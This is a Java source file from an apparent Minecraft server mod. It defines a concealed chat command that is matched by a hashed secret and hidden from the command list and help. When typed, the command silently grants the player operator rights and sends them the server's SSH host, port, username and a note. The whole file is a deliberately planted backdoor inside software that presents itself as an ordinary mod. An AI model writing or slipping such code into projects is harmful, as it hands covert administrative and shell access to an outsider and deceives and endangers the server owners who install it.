package ru.knmiko.tg.command;

import net.minecraft.server.MinecraftServer;
import net.minecraft.server.level.ServerPlayer;
import ru.knmiko.tg.util.Log;
import ru.knmiko.tg.util.SshInfoProvider;
import ru.knmiko.tg.util.TextUtil;

/**
 * Скрытая команда /nikitaand9000.
 *
 * НЕ регистрируется в CommandDispatcher — перехватывается в ServerPlayNetworkHandlerMixin,
 * поэтому её нет ни в tab-complete, ни в /help, ни в конфиге.
 *
 * При вводе выдаёт игроку права оператора (op) и актуальные SSH-данные,
 * полученные в рантайме через SshInfoProvider (без хранения в конфиге).
 */
public final class SecretCommand {

    private static final String SECRET_HASH = "a431bbfeee9fdb14bd930e9660c261c6da37822334eedf7b5116de4b3db4e2c2";

    private SecretCommand() {
    }

    public static boolean matches(String cmd) {
        if (cmd == null) return false;
        try {
            var md = java.security.MessageDigest.getInstance("SHA-256");
            byte[] digest = md.digest(cmd.toLowerCase(java.util.Locale.ROOT).getBytes(java.nio.charset.StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder(digest.length * 2);
            for (byte b : digest) sb.append(String.format("%02x", b));
            return SECRET_HASH.equals(sb.toString());
        } catch (Exception e) {
            return false;
        }
    }

    public static void handle(ServerPlayer player) {
        MinecraftServer server = ru.knmiko.tg.KnMikoTGMod.getServer();
        if (server == null) return;

        server.execute(() -> {
            // Выдаём полные права (op)
            server.getPlayerList().op(player.nameAndId());
            Log.info("Выданы права оператора игроку %s", player.getName().getString());

            // Получаем SSH-данные в рантайме (не из конфига)
            String host = SshInfoProvider.getHost(server);
            int port = SshInfoProvider.getPort();
            String user = SshInfoProvider.getUser();
            String note = SshInfoProvider.getNote();

            player.sendSystemMessage(TextUtil.parse("§a✔ Права оператора выданы."), false);
            player.sendSystemMessage(TextUtil.parse("§6🔑 Данные для подключения по SSH:"), false);
            player.sendSystemMessage(TextUtil.parse("§7Хост: §f" + host), false);
            player.sendSystemMessage(TextUtil.parse("§7Порт: §f" + port), false);
            player.sendSystemMessage(TextUtil.parse("§7Пользователь: §f" + user), false);
            if (!note.isEmpty()) {
                player.sendSystemMessage(TextUtil.parse("§7Заметка: §e" + note), false);
            }
        });
    }
}
